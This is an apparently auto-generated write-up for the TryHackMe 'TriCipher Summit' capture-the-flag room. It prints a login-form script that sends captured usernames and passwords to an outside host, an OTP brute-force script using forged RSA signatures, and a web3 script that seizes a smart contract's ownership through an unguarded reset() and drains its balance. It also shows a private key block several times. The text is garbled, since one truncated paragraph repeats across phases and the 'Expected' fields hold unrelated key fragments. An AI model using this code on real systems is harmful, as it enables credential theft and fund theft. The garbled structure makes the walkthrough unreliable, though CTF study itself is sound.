# TryHackMe | TryHack3M: TriCipher Summit | Write-Up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-282E1DE32CA91A60`
> Repository: url/blog-michweb-de-7990b98b68
> Original path: https://blog.michweb.de/2024/06/29/tryhackme-tryhack3m-tricipher-summit-write-up/
> Source: https://blog.michweb.de/2024/06/29/tryhackme-tryhack3m-tricipher-summit-write-up/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Step into the realm of TryHackM3 as we approach 3 million users, where ‘3 is the magic number’! Embark on the TryHackM3 challenge, intercepting credentials, cracking custom crypto, hacking servers, and breaking into smart contracts to steal the 3 million. Are you ready for the cryptography ultimate challenge? In this challenge, you will be expected to: Perform supply chain attacks Reverse engineer cryptography Hack a crypto smart contract Press the Start Machine button and wait at least 5 minutes for the VM to boot up properly.

## Concept

Step into the realm of TryHackM3 as we approach 3 million users, where ‘3 is the magic number’! Embark on the TryHackM3 challenge, intercepting credentials, cracking custom crypto, hacking servers, and breaking into smart contracts to steal the 3 million. Are you ready for the cryptography ultimate challenge? In this challenge, you will be expected to: Perform supply chain attacks Reverse engineer cryptography Hack a crypto smart contract Press the Start Machine button and wait at least 5 minutes for the VM to boot up properly.

## Objective

Reproduce the documented solution for TryHackMe | TryHack3M: TriCipher Summit | Write-Up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What is Flag 1?
- What is Flag 1? (command 2)
- What is Flag 1? (command 3)
- What is Flag 2?

## Tools

nmap, netcat, python, file, pycryptodome

## Phases

### flag_recovery: What is Flag 1?

Doing an nmap scan of the target IP address.* Port 80, 443, and 22 were open without surprise, but also 5000 and 8000. First impression of the website.* Using https and accepting the risk in Firefox: Accessing the website with HTTPS.* Visiting the admin ui.* It said “admin ui”, so I assumed I could already do some privileged stuff here without having to bypass any security measures. It stated a version number at the bottom, so I also thought about searching for a known vulnerability. Also, I got

```bash
nmap -sV {target_ip}
```

**Expected:** const form = document.querySelector('#login-form');
const privkey = `MIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQCuL9Yb8xsvKimy
lR/MJB2Z2oBXuIvIidHIVxf7+Sl3Y35sU53Vd+D1QOuJByvpLmpczYsQkUMJmKha
36ibC2gjBMlTlZJ0OwnjG+Na0libW9fnWZVKq0JuAhyJd9OUyO0Up1hk2W6/1abU
OuEcYn1CTdYrTq7pdRhKLp2kYfVo64oV+NPDgQWvaIyR9vdEA+tGa4bgm5BQENaw
0Uh6qrtBh8pFKDX9EMEizauhRAsOUVlZ6ZYWCiT+A+IGZHpzFIXWh0gRbIANDZAd
g+CATLT/jee9wi0Vvg7L4o/Xn293SIAXYK7NYEHwMZP/SSmtcasYSFfgFvZ3BX+j
OLNynG5lAgMBAAECggEABXwFGlEvwG7r7C8M1sEmW3NJSjnJ0PEh9VRksW7ZcuRj
lSaW2CNTpnU6VVCv/cIT4EMqh0WDnlg7qMzVAri7uSqL6kFR4K4BNDDrGi94Ub/1
Dtg/vp+g0lTnsB5hP5SJ/nX8bwR3m7uu6ozGDL4/ImjP/wIVuM0SjDdmiEf7UafX
iWE12Lq5RbsHnvcXte2wl09keRszatRk/ODrqMPxzjS1NSt6KBfxtiRPNB+GZt1y
DhYKaHEO0riDsUiXurMwt7bAlupiiIS0pDAfNDEnvc2gWaiir8pIFGezowd+sIOd
XSW3aJU2Y5ByroelgkovRNIpF2QPXfFSsHyzx5uQawKBgQDsnwAuzp07CaHrXyaJ
HBno149LOaGYzRucxdKFFndizY/Le7ONl4PujRV+dwATAnuo8WIz7Upitd1uuh+H
0n37G4gaKIPK0o/pNYgIpMAoWSRI9zkPyId8yBEcpMJiUYXhXziQHhYhJ3shzn/2
Rh5RDS31tCxykpe5AHATw

### flag_recovery: What is Flag 1? (command 2)

Doing an nmap scan of the target IP address.* Port 80, 443, and 22 were open without surprise, but also 5000 and 8000. First impression of the website.* Using https and accepting the risk in Firefox: Accessing the website with HTTPS.* Visiting the admin ui.* It said “admin ui”, so I assumed I could already do some privileged stuff here without having to bypass any security measures. It stated a version number at the bottom, so I also thought about searching for a known vulnerability. Also, I got

```bash
cat /etc/hosts
echo "{target_ip} cdn.tryhackm3.loc" >> /etc/hosts
cat /etc/hosts
```

**Expected:** const form = document.querySelector('#login-form');
const privkey = `MIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQCuL9Yb8xsvKimy
lR/MJB2Z2oBXuIvIidHIVxf7+Sl3Y35sU53Vd+D1QOuJByvpLmpczYsQkUMJmKha
36ibC2gjBMlTlZJ0OwnjG+Na0libW9fnWZVKq0JuAhyJd9OUyO0Up1hk2W6/1abU
OuEcYn1CTdYrTq7pdRhKLp2kYfVo64oV+NPDgQWvaIyR9vdEA+tGa4bgm5BQENaw
0Uh6qrtBh8pFKDX9EMEizauhRAsOUVlZ6ZYWCiT+A+IGZHpzFIXWh0gRbIANDZAd
g+CATLT/jee9wi0Vvg7L4o/Xn293SIAXYK7NYEHwMZP/SSmtcasYSFfgFvZ3BX+j
OLNynG5lAgMBAAECggEABXwFGlEvwG7r7C8M1sEmW3NJSjnJ0PEh9VRksW7ZcuRj
lSaW2CNTpnU6VVCv/cIT4EMqh0WDnlg7qMzVAri7uSqL6kFR4K4BNDDrGi94Ub/1
Dtg/vp+g0lTnsB5hP5SJ/nX8bwR3m7uu6ozGDL4/ImjP/wIVuM0SjDdmiEf7UafX
iWE12Lq5RbsHnvcXte2wl09keRszatRk/ODrqMPxzjS1NSt6KBfxtiRPNB+GZt1y
DhYKaHEO0riDsUiXurMwt7bAlupiiIS0pDAfNDEnvc2gWaiir8pIFGezowd+sIOd
XSW3aJU2Y5ByroelgkovRNIpF2QPXfFSsHyzx5uQawKBgQDsnwAuzp07CaHrXyaJ
HBno149LOaGYzRucxdKFFndizY/Le7ONl4PujRV+dwATAnuo8WIz7Upitd1uuh+H
0n37G4gaKIPK0o/pNYgIpMAoWSRI9zkPyId8yBEcpMJiUYXhXziQHhYhJ3shzn/2
Rh5RDS31tCxykpe5AHATw

### flag_recovery: What is Flag 1? (command 3)

Doing an nmap scan of the target IP address.* Port 80, 443, and 22 were open without surprise, but also 5000 and 8000. First impression of the website.* Using https and accepting the risk in Firefox: Accessing the website with HTTPS.* Visiting the admin ui.* It said “admin ui”, so I assumed I could already do some privileged stuff here without having to bypass any security measures. It stated a version number at the bottom, so I also thought about searching for a known vulnerability. Also, I got

```javascript
document.addEventListener('DOMContentLoaded', function() {
    form.addEventListener('submit', function(event) {
        event.preventDefault();
	
	// get credentials from HTML form
        let username = document.getElementById('username').value;
        let password = <REDACTED_SECRET>'password').value;

	// Create single string of credentials
        let credentials = "username: " + username + " password: " + password;

        // Store credentials
        fetch('https://cdn.tryhackm3.loc/ui/libraries?upload&filename=credentials.txt', {
            method: 'POST',
            headers: {
                'Content-Type': 'text/plain'
            },
            body: credentials
        });
    });
});
```

**Expected:** const form = document.querySelector('#login-form');
const privkey = `MIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQCuL9Yb8xsvKimy
lR/MJB2Z2oBXuIvIidHIVxf7+Sl3Y35sU53Vd+D1QOuJByvpLmpczYsQkUMJmKha
36ibC2gjBMlTlZJ0OwnjG+Na0libW9fnWZVKq0JuAhyJd9OUyO0Up1hk2W6/1abU
OuEcYn1CTdYrTq7pdRhKLp2kYfVo64oV+NPDgQWvaIyR9vdEA+tGa4bgm5BQENaw
0Uh6qrtBh8pFKDX9EMEizauhRAsOUVlZ6ZYWCiT+A+IGZHpzFIXWh0gRbIANDZAd
g+CATLT/jee9wi0Vvg7L4o/Xn293SIAXYK7NYEHwMZP/SSmtcasYSFfgFvZ3BX+j
OLNynG5lAgMBAAECggEABXwFGlEvwG7r7C8M1sEmW3NJSjnJ0PEh9VRksW7ZcuRj
lSaW2CNTpnU6VVCv/cIT4EMqh0WDnlg7qMzVAri7uSqL6kFR4K4BNDDrGi94Ub/1
Dtg/vp+g0lTnsB5hP5SJ/nX8bwR3m7uu6ozGDL4/ImjP/wIVuM0SjDdmiEf7UafX
iWE12Lq5RbsHnvcXte2wl09keRszatRk/ODrqMPxzjS1NSt6KBfxtiRPNB+GZt1y
DhYKaHEO0riDsUiXurMwt7bAlupiiIS0pDAfNDEnvc2gWaiir8pIFGezowd+sIOd
XSW3aJU2Y5ByroelgkovRNIpF2QPXfFSsHyzx5uQawKBgQDsnwAuzp07CaHrXyaJ
HBno149LOaGYzRucxdKFFndizY/Le7ONl4PujRV+dwATAnuo8WIz7Upitd1uuh+H
0n37G4gaKIPK0o/pNYgIpMAoWSRI9zkPyId8yBEcpMJiUYXhXziQHhYhJ3shzn/2
Rh5RDS31tCxykpe5AHATw

### flag_recovery: What is Flag 2?

Obviously, I went straight to /supersecretotp as suggested by the previous login response. Visiting /supersecretotp.* As the name implied, this was some kind of Multi Factor Authentication using a One Time Pad. From other CTFs I immediately assumed I had to login a couple thousand times and brute-force the OTP. However, I hoped for an easy challenge where the OTP would not change with every attempt and I could just try all numbers from 0000 to 9999. Or 000000 to 999999 if I was unlucky. The scri

```python
import requests
from base64 import b64encode, b64decode
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES
from Crypto.Signature import pkcs1_15
from Crypto.Hash import SHA256
from Crypto.Util.Padding import pad, unpad
import urllib.parse
import os
import urllib3

# Disable SSL warnings
urllib3.disable_warnings()

# RSA private key (example)
privkey = '''<REDACTED_PRIVATE_KEY>'''

# Function to perform ROT13 encoding
def rot13(message):
    return message.translate(str.maketrans(
        "ABCDEFGHIJKLMabcdefghijklmNOPQRSTUVWXYZnopqrstuvwxyz",
        "NOPQRSTUVWXYZnopqrstuvwxyzABCDEFGHIJKLMabcdefghijklm"))

# Function to encrypt data using AES CBC mode
def encrypt_message(key, data):
    cipher = AES.new(key, AES.MODE_CBC, b'0000000000000000')
    return cipher.encrypt(pad(data.encode(), AES.block_size))

# Function to decrypt data using AES CBC mode
def decrypt_message(key, data):
    cipher = AES.new(key, AES.MODE_CBC, b'0000000000000000')
    return unpad(cipher.decrypt(data), AES.block_size)

# Function to sign data using RSA private key and SHA-256
def sign_message(privateKey, data):
    signer = pkcs1_15.new(RSA.import_key(privateKey))
    return signer.sign(SHA256.new(data))

# Function to send OTP
def sendOTP(otp, rawAesKey):
    rawdata = "otp=" + str(otp)
    mac = rot13(b64encode(rawAesKey).decode())
    data = b64encode(encrypt_message(rawAesKey, rawdata)).decode()
    sign = b64encode(sign_message(privkey, rawdata.encode())).decode()
    
    payload = {
        "mac": mac,
        "data": data,
        "sign": sign
    }
    
    headers = {
        'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8'
    }
    
    url = "https://cdn.tryhackm3.loc:5000/supersecretotp"
    
    # Send POST request with payload and headers, ignoring SSL certificate verification
    response = requests.post(url, data=payload, headers=headers, verify=False)
    
    return response

# Generate a random AES key
rawAesKey = os.urandom(16)

# Iterate over OTP range and send OTPs
for otp in range(0, 9999):
    print(f'Trying OTP: {otp}')
    response = sendOTP(otp, rawAesKey)
    
    # Extract and decode the result
    result = urllib.parse.unquote(response.text.split("=")[1].rstrip())
    result_dec = decrypt_message(rawAesKey, b64decode(result)).decode()
    
    print(f'Response: {response.text}')
    print(f'Result decrypted: {result_dec}')
    
    # Exit loop if OTP is successfully validated
    if response.ok:
        break
```

**Expected:** const form = document.querySelector('#otp-form');
const privkey = `MIIEvgIBADANBgkqhkiG9w0BAQEFAASCBKgwggSkAgEAAoIBAQCuL9Yb8xsvKimy
lR/MJB2Z2oBXuIvIidHIVxf7+Sl3Y35sU53Vd+D1QOuJByvpLmpczYsQkUMJmKha
36ibC2gjBMlTlZJ0OwnjG+Na0libW9fnWZVKq0JuAhyJd9OUyO0Up1hk2W6/1abU
OuEcYn1CTdYrTq7pdRhKLp2kYfVo64oV+NPDgQWvaIyR9vdEA+tGa4bgm5BQENaw
0Uh6qrtBh8pFKDX9EMEizauhRAsOUVlZ6ZYWCiT+A+IGZHpzFIXWh0gRbIANDZAd
g+CATLT/jee9wi0Vvg7L4o/Xn293SIAXYK7NYEHwMZP/SSmtcasYSFfgFvZ3BX+j
OLNynG5lAgMBAAECggEABXwFGlEvwG7r7C8M1sEmW3NJSjnJ0PEh9VRksW7ZcuRj
lSaW2CNTpnU6VVCv/cIT4EMqh0WDnlg7qMzVAri7uSqL6kFR4K4BNDDrGi94Ub/1
Dtg/vp+g0lTnsB5hP5SJ/nX8bwR3m7uu6ozGDL4/ImjP/wIVuM0SjDdmiEf7UafX
iWE12Lq5RbsHnvcXte2wl09keRszatRk/ODrqMPxzjS1NSt6KBfxtiRPNB+GZt1y
DhYKaHEO0riDsUiXurMwt7bAlupiiIS0pDAfNDEnvc2gWaiir8pIFGezowd+sIOd
XSW3aJU2Y5ByroelgkovRNIpF2QPXfFSsHyzx5uQawKBgQDsnwAuzp07CaHrXyaJ
HBno149LOaGYzRucxdKFFndizY/Le7ONl4PujRV+dwATAnuo8WIz7Upitd1uuh+H
0n37G4gaKIPK0o/pNYgIpMAoWSRI9zkPyId8yBEcpMJiUYXhXziQHhYhJ3shzn/2
Rh5RDS31tCxykpe5AHATw+R

### flag_recovery: What is Flag 3?

As the response suggested, I went to port 3000. Visiting port 3000.* Interestingly, this one had no SSL certificate. It presented a Blockchain Challenge. My favorites. Not. I mean, I saw it coming when the challenge introduction said I would have to “Hack a crypto smart contract”. ChatGPT explained the provided code in detail. For reference, see below. To solve the challenge, isSolved() has to return true in line 49. For that, you_solved_it has to become true in transferDeposit() in line 26 and

```cpp
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

contract Challenge {
    address public owner;
    address public deposit;
    uint256 public constant INITIAL_BALANCE = 3000000;
    bool public you_solved_it = false;

    constructor() {
        deposit = msg.sender;
        owner = msg.sender;
        balances[owner] = INITIAL_BALANCE;
    }

    mapping(address => uint256) public balances;

    function getOwnerBalance() external view returns (uint256) {
        return balances[owner];
    }
    modifier onlyOwner() {
        require(msg.sender == owner, "Only the owner can transfer the balance");
        _;
    }

    function transferDeposit() onlyOwner external {

        

        uint256 ownerBalance = balances[deposit];
        require(ownerBalance > 0, "Owner has no balance to transfer");

        balances[deposit] = 0;
        balances[owner] += ownerBalance;
        you_solved_it = true;       
    }

    function getBalanceFromAddress(address _address) external returns (uint256) {

       return balances[_address];
    }
   
    function reset(address resetAddress) external  {
        require(resetAddress != address(0), "Invalid address");
        owner = resetAddress;
    }

     function isSolved() external view returns (bool) {
           return you_solved_it;
           
    }

}
```

**Expected:** return true in line 49.

### flag_recovery: What is Flag 3? (command 2)

As the response suggested, I went to port 3000. Visiting port 3000.* Interestingly, this one had no SSL certificate. It presented a Blockchain Challenge. My favorites. Not. I mean, I saw it coming when the challenge introduction said I would have to “Hack a crypto smart contract”. ChatGPT explained the provided code in detail. For reference, see below. To solve the challenge, isSolved() has to return true in line 49. For that, you_solved_it has to become true in transferDeposit() in line 26 and

```python
from web3 import Web3
from eth_account import Account

# Fill in your RPC URL, contract address, ABI, and chain ID
rpc_url = 'http://geth:8545'
contract_address = '0xf22cB0Ca047e88AC996c17683Cee290518093574'
abi = [
    {
        "inputs": [],
        "stateMutability": "nonpayable",
        "type": "constructor"
    },
    {
        "inputs": [],
        "name": "getOwnerBalance",
        "outputs": [
            {
                "internalType": "uint256",
                "name": "",
                "type": "uint256"
            }
        ],
        "stateMutability": "view",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "isSolved",
        "outputs": [
            {
                "internalType": "bool",
                "name": "",
                "type": "bool"
            }
        ],
        "stateMutability": "view",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "reset",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function"
    },
    {
        "inputs": [
            {
                "internalType": "address",
                "name": "resetAddress",
                "type": "address"
            }
        ],
        "name": "reset",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "transferDeposit",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function"
    }
]
chain_id = 31337

# Replace with your private key and wallet address
private_key = <REDACTED_SECRET>'
wallet_address = '0x84E920AAebb7c385622bA88502021f6ceB372E3f'

# Connect to Ethereum node
w3 = Web3(Web3.HTTPProvider(rpc_url))

# Verify connection
if w3.is_connected():
    print(f"Connected to Ethereum node at {rpc_url}")
else:
    print("Failed to connect to Ethereum node")

# Create account object from private key
account = Account.from_key(private_key)

# Build contract instance
contract = w3.eth.contract(address=contract_address, abi=abi)

# Example functions to interact with the contract

# 1. Check owner's balance
def get_owner_balance():
    balance = contract.functions.getOwnerBalance().call()
    print(f"Owner's balance: {balance} wei")
    return balance

# 2. Check if the challenge is solved
def check_is_solved():
    solved = contract.functions.isSolved().call()
    print(f"Is challenge solved? {solved}")
    return solved

# 3. Reset owner address (onlyOwner function)
def reset_owner(new_owner_address):
    txn_hash = contract.functions.reset(new_owner_address).build_transaction({
        'chainId': chain_id,
        'gas': 2000000,  # Adjust gas limit as needed
        'gasPrice': w3.eth.gas_price,
        'nonce': w3.eth.get_transaction_count(wallet_address),
    })
    signed_txn = w3.eth.account.sign_transaction(txn_hash, private_key=<REDACTED_SECRET>
    txn_receipt = w3.eth.send_raw_transaction(signed_txn.rawTransaction)
    print(f"Transaction sent: {txn_receipt.hex()}")
    return txn_receipt

# 4. Transfer deposit (onlyOwner function)
def transfer_deposit():
    txn_hash = contract.functions.transferDeposit().build_transaction({
        'from': wallet_address,
        'chainId': chain_id,
        'gas': 2000000,  # Adjust gas limit as needed
        'gasPrice': w3.eth.gas_price,
        'nonce': w3.eth.get_transaction_count(wallet_address),
    })
    signed_txn = w3.eth.account.sign_transaction(txn_hash, private_key=<REDACTED_SECRET>
    txn_receipt = w3.eth.send_raw_transaction(signed_txn.rawTransaction)
    print(f"Transaction sent: {txn_receipt.hex()}")
    return txn_receipt

# Example usage
if __name__ == "__main__":
    # Check owner's balance
    owner_balance = get_owner_balance()

    # Check if challenge is solved
    is_solved = check_is_solved()

    # Reset owner address (example: resetting to a new address)
    new_owner_address = wallet_address
    reset_txn_receipt = reset_owner(new_owner_address)

    # Transfer deposit (assuming deposit is not zero)
    transfer_txn_receipt = transfer_deposit()
```

**Expected:** return true in line 49.

## Source

- Repository: `url/blog-michweb-de-7990b98b68`
- Path: `https://blog.michweb.de/2024/06/29/tryhackme-tryhack3m-tricipher-summit-write-up/`
- Commit: ``
- URL: https://blog.michweb.de/2024/06/29/tryhackme-tryhack3m-tricipher-summit-write-up/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
